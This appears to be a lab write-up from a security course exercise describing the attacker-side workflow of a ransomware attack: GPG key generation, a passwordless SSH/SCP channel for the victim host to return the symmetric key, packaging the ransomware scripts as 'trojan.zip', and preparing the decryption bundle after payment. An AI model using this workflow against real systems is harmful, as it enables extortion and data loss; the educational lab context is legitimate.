## Malware Prep on attacker01 Box:
 - Once we have completed our prep on the victim box, and both of our encrypt.ps1 and decrypt.ps1 scripts ready to be deployed onto the target machine, we can begin working on generating important key pairs critical to the success of our ransomware, as well as the reliability of our decryption on behalf of the victim. 
 - We are using a CentOS 7 minimal box that we've added the "actor" account to, in which we can store the files we will be shipping to the user within the encrypt/ folder and the files to decrypt in decrypt/
 - You will be prompted to enter a password upon completion of the key generation, it is absolutely critical that this password be highly complex, and stored somewhere safe as you will need it later. 
```
[actor@web02]# sudo gpg --gen-key
What Kind of Key: 1 (RSA and RSA)
Keysize: 2048
Expiration: 0 (enter) 
Y
Real Name
ThreatActor@protonmail.com
Password: SEC440Labs!
#Proceed with defaults, the most important setting here is the email, which we should use some anonymous protonmail account but we don’t need to access it. 
```
 - We are able to view the key we just created by issuing the following command, which will return the UID of the user who's associated with that key (Threat Actor threatactor@protonmail.com): 
`[actor@web02]# sudo gpg --list-keys`
 - Finally we can export our public key using our previously generated private key with the following: 
[actor@web02]# sudo gpg --armor --output mypublickey.gpg --export email@protonmail.com
- Copy the .gpg public key file into the same folder as your ransomware ps1 script, in my case I created a folder called ‘malware’ and stored all the files in there.
```
[actor@web02]$ mkdir malware
[actor@web02]$ mv mypubkey.gpg malware/
```
### Generating SSH keypair to allow for non-interactive SCP return of symmetric key. 
`[actor@web02]$ ssh-keygen -t rsa -b 4096 -f $HOME/malware/id_rsa -N ‘’`
 - Lets keep a named copy of our victim public key, with one to add to .ssh/authorized_keys, and one to send to the victim for scp: 
```
[actor@web02]$ cd malware/
[actor@web02]$ cp id_rsa.pub ../.ssh/authorized_keys
```
 - Finally we need to adjust some permissions to allow for passwordless SCP
```
[actor@web02]$ chmod 700 .ssh
[actor@web02]$ chmod 644 .ssh/authorized_keys
```
 - I am using the very simple ‘zip’ function in Linux to compress our keys and powershell file into something that’s much smaller. 
```
# If not already installed, install zip using the command below
[actor@web02]$ sudo yum -y install zip
[actor@web02]$ zip -r trojan.zip malware/
```
 - Now that we have our zipped malware, this is ready to be deployed on any single target host, and when it is finished it will send both the folders that were encrypted as well as the symmetric key that we can use to decrypt them once they pay us the ransom. 

## Decrypting Files on Target System
 - So we've gotten our ransom payment in the form of Tom Brady jerseys, and we are ready to let the victim get back to work. 
 - All we need to do is first decrypt the symmetric key we used to encrypt their files using our own private key (as well as the password we set earlier) and then combine that key with the list of folders that we encrypted on the target system and the decrypt.ps1 script. \
`[actor@web02]$ sudo gpg -d -r emailOfUser secretKeyToDecrypt.txt.gpg > secretkeytodecrypt.txt`
 - We are making a folder called ‘decrypt’ that we can zip and send to the victim \
```
[actor@web02]$ mkdir decrypt
[actor@web02]$ mv secretkeytodecrypt.txt decrypt/
[actor@web02]$ mv encryptedFolders.txt decrypt/
```
- In our test scenario, we have already written and stored our decrypt.ps1 script in decrypt/ folder. 
```
[actor@web02]$ ls decrypt/
encryptedfiles.txt
Secretkeytodecrypt.txt
Decrypt.ps1
[actor@web02]$ zip -r decryptYourFiles.zip decrypt\
```
- All that is left is to send that zipped folder to the victim, have the victim extract and then simply run the ps1 script in the same manner they did before and all of their files will be restored with the original .gpg files completely removed from the system. 



